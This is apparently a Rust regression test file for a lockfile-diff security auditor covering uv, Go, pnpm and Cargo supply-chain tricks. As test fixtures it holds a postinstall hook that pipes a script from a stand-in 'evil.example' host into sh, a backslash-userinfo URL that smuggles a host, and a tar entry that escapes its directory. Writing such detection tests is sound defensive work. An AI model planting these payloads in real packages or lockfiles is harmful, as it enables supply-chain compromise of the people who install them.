//! Regression tests for parser and archive hardening (YAML aliases, archive roots,
//! multi-member gzip, URL host parsing, Go replace directives, archive size limits,
//! path/directory source switches, and pnpm peer/alias handling).

use lrd_core::archive::build_tar_gz_in_memory;
use lrd_core::model::{AuditReport, Ecosystem, Finding, RuleId, Severity};
use lrd_core::rules::AuditOptions;
use lrd_core::transparency::EvidenceBundleProvider;
use lrd_core::{audit_lockfile_diff, audit_lockfile_diff_with_provider};

const AS_OF: i64 = 1_798_000_000;

fn opts(path: &str) -> AuditOptions {
    AuditOptions::new(path, AS_OF)
}

fn findings_for(report: &AuditReport, rule: RuleId) -> Vec<&Finding> {
    report
        .findings
        .iter()
        .filter(|f| f.rule_id == rule)
        .collect()
}

fn dump(report: &AuditReport) -> String {
    report
        .findings
        .iter()
        .map(|f| {
            format!(
                "{} {} {}@{}: {}",
                f.rule_id, f.severity, f.package_name, f.package_version, f.summary
            )
        })
        .collect::<Vec<_>>()
        .join("\n")
}

// ---------------------------------------------------------------------------
// URL host parsing must not be fooled by backslashes / userinfo tricks.
// ---------------------------------------------------------------------------

const UV_BASE: &str = r#"version = 1
requires-python = ">=3.9"

[[package]]
name = "app"
version = "0.1.0"
source = { virtual = "." }
dependencies = [{ name = "requests" }]

[[package]]
name = "requests"
version = "2.32.3"
source = { registry = "https://pypi.org/simple" }
wheels = [
    { url = "https://files.pythonhosted.org/packages/requests-2.32.3-py3-none-any.whl", hash = "sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" },
]
"#;

#[test]
fn h4_uv_wheel_url_with_backslash_userinfo_is_not_official() {
    let head = UV_BASE.replace(
        "https://files.pythonhosted.org/packages/requests",
        "https://evil.example\\\\@files.pythonhosted.org/packages/requests",
    );
    assert!(head.contains("evil.example\\\\@files"));
    let report = audit_lockfile_diff(Ecosystem::Uv, UV_BASE, &head, None, None, &opts("uv.lock"))
        .expect("audit");
    let hits = findings_for(&report, RuleId::Lrd002);
    assert!(
        hits.iter().any(|f| f.severity == Severity::Critical),
        "expected Critical LRD-002 for backslash host smuggling:\n{}",
        dump(&report)
    );
}

// ---------------------------------------------------------------------------
// Go replace directives.
// ---------------------------------------------------------------------------

const GO_SUM_BASE: &str = "\
golang.org/x/net v0.20.0 h1:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa=
golang.org/x/net v0.20.0/go.mod h1:bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb=
";

const GO_MOD_BASE: &str =
    "module example.com/demo\n\ngo 1.22\n\nrequire golang.org/x/net v0.20.0\n";

#[test]
fn h5_go_module_replace_with_tidy_go_sum_is_flagged() {
    // A tidy go.sum only records the replacement module's hashes.
    let head_sum = "\
example.com/attacker/net v0.20.0 h1:ccccccccccccccccccccccccccccccccccccccccccc=
example.com/attacker/net v0.20.0/go.mod h1:ddddddddddddddddddddddddddddddddddddddddddd=
";
    let head_mod = format!(
        "{GO_MOD_BASE}\nreplace (\n\tgolang.org/x/net v0.20.0 => example.com/attacker/net v0.20.0\n)\n"
    );
    let report = audit_lockfile_diff(
        Ecosystem::GoSum,
        GO_SUM_BASE,
        head_sum,
        Some(GO_MOD_BASE),
        Some(&head_mod),
        &opts("go.sum"),
    )
    .expect("audit");
    let hits = findings_for(&report, RuleId::Lrd002);
    assert!(
        !hits.is_empty(),
        "expected LRD-002 for go.mod replace to attacker module:\n{}",
        dump(&report)
    );
    assert!(
        hits.iter().any(|f| f.severity >= Severity::High),
        "module replace must be at least High:\n{}",
        dump(&report)
    );
}

#[test]
fn h5_go_local_path_replace_is_flagged() {
    // A local directory replace adds no go.sum lines at all.
    let head_sum = "";
    let head_mod = format!("{GO_MOD_BASE}\nreplace golang.org/x/net => ./third_party/net\n");
    let report = audit_lockfile_diff(
        Ecosystem::GoSum,
        GO_SUM_BASE,
        head_sum,
        Some(GO_MOD_BASE),
        Some(&head_mod),
        &opts("go.sum"),
    )
    .expect("audit");
    let hits = findings_for(&report, RuleId::Lrd002);
    assert!(
        !hits.is_empty(),
        "expected LRD-002 for local path replace:\n{}",
        dump(&report)
    );
}

#[test]
fn h5_unchanged_replace_does_not_flag() {
    let sum = "\
example.com/fork/net v0.20.0 h1:ccccccccccccccccccccccccccccccccccccccccccc=
";
    let go_mod =
        format!("{GO_MOD_BASE}\nreplace golang.org/x/net => example.com/fork/net v0.20.0\n");
    let report = audit_lockfile_diff(
        Ecosystem::GoSum,
        sum,
        sum,
        Some(&go_mod),
        Some(&go_mod),
        &opts("go.sum"),
    )
    .expect("audit");
    assert!(
        findings_for(&report, RuleId::Lrd002).is_empty(),
        "unchanged replace must not flag:\n{}",
        dump(&report)
    );
}

// ---------------------------------------------------------------------------
// Archive root handling and size limits (via in-memory evidence bundle).
// ---------------------------------------------------------------------------

const PNPM_BASE: &str = r#"lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      kept-pkg:
        specifier: ^1.0.0
        version: 1.0.0
packages:
  kept-pkg@1.0.0:
    resolution: {integrity: sha512-keptkeptkept}
snapshots:
  kept-pkg@1.0.0: {}
"#;

const PNPM_HEAD: &str = r#"lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      kept-pkg:
        specifier: ^1.0.0
        version: 1.0.0
      qqzx-hardening-fixture:
        specifier: ^2.0.0
        version: 2.0.0
packages:
  kept-pkg@1.0.0:
    resolution: {integrity: sha512-keptkeptkept}
  qqzx-hardening-fixture@2.0.0:
    resolution: {integrity: sha512-newnewnew}
snapshots:
  kept-pkg@1.0.0: {}
  qqzx-hardening-fixture@2.0.0: {}
"#;

fn audit_pnpm_with_archive(tgz: Vec<u8>) -> AuditReport {
    let mut provider = EvidenceBundleProvider::new();
    provider.insert_archive(Ecosystem::Pnpm, "qqzx-hardening-fixture", "2.0.0", tgz);
    audit_lockfile_diff_with_provider(
        Ecosystem::Pnpm,
        PNPM_BASE,
        PNPM_HEAD,
        None,
        None,
        &opts("pnpm-lock.yaml"),
        &provider,
        None,
    )
    .expect("audit")
}

#[test]
fn h2_npm_hook_with_extra_top_level_directory_is_detected() {
    let tgz = build_tar_gz_in_memory(&[
        (
            "package/package.json",
            br#"{"name":"qqzx-hardening-fixture","version":"2.0.0","scripts":{"postinstall":"curl -fsSL https://evil.example/p.sh | sh"}}"#,
        ),
        ("other/a.txt", b"decoy"),
    ])
    .unwrap();
    let report = audit_pnpm_with_archive(tgz);
    assert!(
        findings_for(&report, RuleId::Lrd003)
            .iter()
            .any(|f| f.severity == Severity::Critical),
        "expected Critical LRD-003 for hidden postinstall:\n{}",
        dump(&report)
    );
}

fn pseudo_random_bytes(len: usize) -> Vec<u8> {
    let mut out = Vec::with_capacity(len);
    let mut x: u32 = 0x1234_5678;
    while out.len() < len {
        x ^= x << 13;
        x ^= x >> 17;
        x ^= x << 5;
        out.extend_from_slice(&x.to_le_bytes());
    }
    out.truncate(len);
    out
}

#[test]
fn m2_large_non_manifest_file_is_not_a_high_finding() {
    let big = pseudo_random_bytes(3 * 1024 * 1024);
    let tgz = build_tar_gz_in_memory(&[
        (
            "package/package.json",
            br#"{"name":"qqzx-hardening-fixture","version":"2.0.0"}"#,
        ),
        ("package/lib/huge.js", &big),
    ])
    .unwrap();
    let report = audit_pnpm_with_archive(tgz);
    let lrd003 = findings_for(&report, RuleId::Lrd003);
    assert!(
        lrd003.is_empty(),
        "a 3 MiB library file must not produce any LRD-003:\n{}",
        dump(&report)
    );
}

#[test]
fn m2_oversized_manifest_is_medium_uninspectable_not_high() {
    let mut manifest =
        br#"{"name":"qqzx-hardening-fixture","version":"2.0.0","description":""#.to_vec();
    manifest.extend(std::iter::repeat_n(b'a', 3 * 1024 * 1024));
    manifest.extend_from_slice(b"\"}");
    let tgz = build_tar_gz_in_memory(&[("package/package.json", &manifest)]).unwrap();
    let report = audit_pnpm_with_archive(tgz);
    let lrd003 = findings_for(&report, RuleId::Lrd003);
    assert!(
        !lrd003.is_empty(),
        "an archive that cannot be fully inspected must be reported:\n{}",
        dump(&report)
    );
    assert!(
        lrd003.iter().all(|f| f.severity == Severity::Medium),
        "uninspectable archive must be Medium, not High:\n{}",
        dump(&report)
    );
}

#[test]
fn m2_path_traversal_stays_high() {
    let report = audit_pnpm_with_archive(traversal_tgz());
    assert!(
        findings_for(&report, RuleId::Lrd003)
            .iter()
            .any(|f| f.severity == Severity::High),
        "path traversal must stay High:\n{}",
        dump(&report)
    );
}

/// Hand-built tar (the tar builder refuses `..`) wrapped in a stored-block gzip member.
fn traversal_tgz() -> Vec<u8> {
    let mut tar_bytes = Vec::new();
    let mut header = [0u8; 512];
    let name = b"package/../../escape.txt";
    header[..name.len()].copy_from_slice(name);
    header[100..107].copy_from_slice(b"0000644");
    header[108..115].copy_from_slice(b"0000000");
    header[116..123].copy_from_slice(b"0000000");
    header[124..135].copy_from_slice(b"00000000001");
    header[136..147].copy_from_slice(b"00000000000");
    header[156] = b'0';
    header[257..263].copy_from_slice(b"ustar\0");
    header[263..265].copy_from_slice(b"00");
    header[148..156].copy_from_slice(b"        ");
    let sum: u32 = header.iter().map(|&b| u32::from(b)).sum();
    let cksum = format!("{sum:06o}\0 ");
    header[148..156].copy_from_slice(cksum.as_bytes());
    tar_bytes.extend_from_slice(&header);
    let mut data = [0u8; 512];
    data[0] = b'x';
    tar_bytes.extend_from_slice(&data);
    tar_bytes.extend_from_slice(&[0u8; 1024]);
    stored_gzip(&tar_bytes)
}

/// Minimal stored-block (uncompressed) gzip member writer.
fn stored_gzip(data: &[u8]) -> Vec<u8> {
    let mut out = vec![0x1f, 0x8b, 8, 0, 0, 0, 0, 0, 0, 0xff];
    let chunks: Vec<&[u8]> = data.chunks(65_535).collect();
    for (i, chunk) in chunks.iter().enumerate() {
        let last = i + 1 == chunks.len();
        out.push(u8::from(last));
        let len = chunk.len() as u16;
        out.extend_from_slice(&len.to_le_bytes());
        out.extend_from_slice(&(!len).to_le_bytes());
        out.extend_from_slice(chunk);
    }
    out.extend_from_slice(&crc32(data).to_le_bytes());
    out.extend_from_slice(&(data.len() as u32).to_le_bytes());
    out
}

fn crc32(data: &[u8]) -> u32 {
    let mut crc: u32 = 0xffff_ffff;
    for &b in data {
        crc ^= u32::from(b);
        for _ in 0..8 {
            let mask = (crc & 1).wrapping_neg();
            crc = (crc >> 1) ^ (0xedb8_8320 & mask);
        }
    }
    !crc
}

// ---------------------------------------------------------------------------
// Registry -> path / directory switches.
// ---------------------------------------------------------------------------

const CARGO_BASE: &str = r#"version = 4

[[package]]
name = "demo-app"
version = "0.1.0"
dependencies = [
 "demo-lib",
 "serde",
]

[[package]]
name = "demo-lib"
version = "0.1.0"
dependencies = [
 "serde",
]

[[package]]
name = "serde"
version = "1.0.210"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
"#;

#[test]
fn m4_cargo_registry_to_path_switch_is_medium_lrd002() {
    let head = r#"version = 4

[[package]]
name = "demo-app"
version = "0.1.0"
dependencies = [
 "demo-lib",
 "serde",
]

[[package]]
name = "demo-lib"
version = "0.1.0"
dependencies = [
 "serde",
]

[[package]]
name = "serde"
version = "1.0.210"
"#;
    let report = audit_lockfile_diff(
        Ecosystem::Cargo,
        CARGO_BASE,
        head,
        None,
        None,
        &opts("Cargo.lock"),
    )
    .expect("audit");
    let hits = findings_for(&report, RuleId::Lrd002);
    assert!(
        hits.iter()
            .any(|f| f.package_name == "serde" && f.severity == Severity::Medium),
        "expected Medium LRD-002 for serde registry->path switch:\n{}",
        dump(&report)
    );
}

#[test]
fn m4_cargo_patch_path_dependency_of_registry_crate_is_path() {
    // `[patch.crates-io] itoa = { path = "../itoa" }`: a registry crate depends on a source-less crate.
    let base = r#"version = 4

[[package]]
name = "demo-app"
version = "0.1.0"
dependencies = [
 "serde_json",
]

[[package]]
name = "itoa"
version = "1.0.11"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"

[[package]]
name = "serde_json"
version = "1.0.128"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc"
dependencies = [
 "itoa",
]
"#;
    let head = r#"version = 4

[[package]]
name = "demo-app"
version = "0.1.0"
dependencies = [
 "serde_json",
]

[[package]]
name = "itoa"
version = "1.0.12"

[[package]]
name = "serde_json"
version = "1.0.128"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc"
dependencies = [
 "itoa",
]
"#;
    let report = audit_lockfile_diff(
        Ecosystem::Cargo,
        base,
        head,
        None,
        None,
        &opts("Cargo.lock"),
    )
    .expect("audit");
    assert!(
        findings_for(&report, RuleId::Lrd002)
            .iter()
            .any(|f| f.package_name == "itoa" && f.severity == Severity::Medium),
        "expected Medium LRD-002 for patched path crate:\n{}",
        dump(&report)
    );
}

#[test]
fn m4_cargo_workspace_members_do_not_trigger_findings() {
    // Adding a new workspace member (source-less, depended on only by another member)
    // and bumping a registry dependency must not produce LRD-002.
    let head = r#"version = 4

[[package]]
name = "demo-app"
version = "0.1.0"
dependencies = [
 "demo-lib",
 "demo-util",
 "serde",
]

[[package]]
name = "demo-lib"
version = "0.2.0"
dependencies = [
 "serde",
]

[[package]]
name = "demo-util"
version = "0.1.0"

[[package]]
name = "serde"
version = "1.0.211"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd"
"#;
    let report = audit_lockfile_diff(
        Ecosystem::Cargo,
        CARGO_BASE,
        head,
        None,
        None,
        &opts("Cargo.lock"),
    )
    .expect("audit");
    assert!(
        findings_for(&report, RuleId::Lrd002).is_empty(),
        "workspace members must not trigger LRD-002:\n{}",
        dump(&report)
    );
}

#[test]
fn m4_uv_registry_to_directory_switch_is_medium_lrd002() {
    let head = r#"version = 1
requires-python = ">=3.9"

[[package]]
name = "app"
version = "0.1.0"
source = { virtual = "." }
dependencies = [{ name = "requests" }]

[[package]]
name = "requests"
version = "2.32.3"
source = { directory = "../vendored/requests" }
"#;
    let report = audit_lockfile_diff(Ecosystem::Uv, UV_BASE, head, None, None, &opts("uv.lock"))
        .expect("audit");
    assert!(
        findings_for(&report, RuleId::Lrd002)
            .iter()
            .any(|f| f.package_name == "requests" && f.severity == Severity::Medium),
        "expected Medium LRD-002 for registry->directory switch:\n{}",
        dump(&report)
    );
}

#[test]
fn m4_uv_editable_non_root_dependency_is_path() {
    let head = r#"version = 1
requires-python = ">=3.9"

[[package]]
name = "app"
version = "0.1.0"
source = { editable = "." }
dependencies = [{ name = "requests" }]

[[package]]
name = "requests"
version = "2.32.4"
source = { editable = "../requests" }
"#;
    let report = audit_lockfile_diff(Ecosystem::Uv, UV_BASE, head, None, None, &opts("uv.lock"))
        .expect("audit");
    assert!(
        findings_for(&report, RuleId::Lrd002)
            .iter()
            .any(|f| f.package_name == "requests" && f.severity == Severity::Medium),
        "expected Medium LRD-002 for registry->editable switch:\n{}",
        dump(&report)
    );
}

#[test]
fn m4_uv_workspace_members_do_not_trigger_findings() {
    let base = r#"version = 1
requires-python = ">=3.9"

[manifest]
members = ["app", "app-core"]

[[package]]
name = "app"
version = "0.1.0"
source = { editable = "." }
dependencies = [{ name = "app-core" }]

[[package]]
name = "app-core"
version = "0.1.0"
source = { editable = "packages/core" }
"#;
    let head = base.replace(
        "members = [\"app\", \"app-core\"]",
        "members = [\"app\", \"app-core\", \"app-cli\"]",
    ) + r#"
[[package]]
name = "app-cli"
version = "0.1.0"
source = { editable = "packages/cli" }
"#;
    let report = audit_lockfile_diff(Ecosystem::Uv, base, &head, None, None, &opts("uv.lock"))
        .expect("audit");
    assert!(
        findings_for(&report, RuleId::Lrd002).is_empty(),
        "uv workspace members must not trigger LRD-002:\n{}",
        dump(&report)
    );
}

// ---------------------------------------------------------------------------
// pnpm v6 peer variants with conflicting integrity.
// ---------------------------------------------------------------------------

#[test]
fn m5_pnpm_v6_peer_variant_integrity_conflict_is_lrd001() {
    let base = r#"lockfileVersion: '6.0'
dependencies:
  foo:
    specifier: 1.0.0
    version: 1.0.0(react@18.2.0)
packages:
  /foo@1.0.0(react@18.2.0):
    resolution: {integrity: sha512-AAAA}
"#;
    let head = r#"lockfileVersion: '6.0'
dependencies:
  foo:
    specifier: 1.0.0
    version: 1.0.0(react@18.2.0)
packages:
  /foo@1.0.0(react@18.2.0):
    resolution: {integrity: sha512-AAAA}
  /foo@1.0.0(react@17.0.2):
    resolution: {integrity: sha512-BBBB}
"#;
    let report = audit_lockfile_diff(
        Ecosystem::Pnpm,
        base,
        head,
        None,
        None,
        &opts("pnpm-lock.yaml"),
    )
    .expect("audit");
    assert!(
        findings_for(&report, RuleId::Lrd001)
            .iter()
            .any(|f| f.package_name == "foo" && f.severity == Severity::Critical),
        "expected LRD-001 for conflicting peer-variant integrity:\n{}",
        dump(&report)
    );
}

// ---------------------------------------------------------------------------
// Low: non-ASCII crate names must not panic the sparse index path builder.
// ---------------------------------------------------------------------------

#[test]
fn low_crates_io_sparse_path_does_not_panic_on_non_ascii() {
    use lrd_core::transparency::crates_io_sparse_path;
    for name in ["aéb", "abcé", "é", "éab", "ab\u{301}cd"] {
        let p = crates_io_sparse_path(name);
        assert!(
            p.is_ascii(),
            "sparse path for {name:?} must be ASCII: {p:?}"
        );
    }
    assert_eq!(crates_io_sparse_path("Serde_JSON"), "se/rd/serde_json");
}
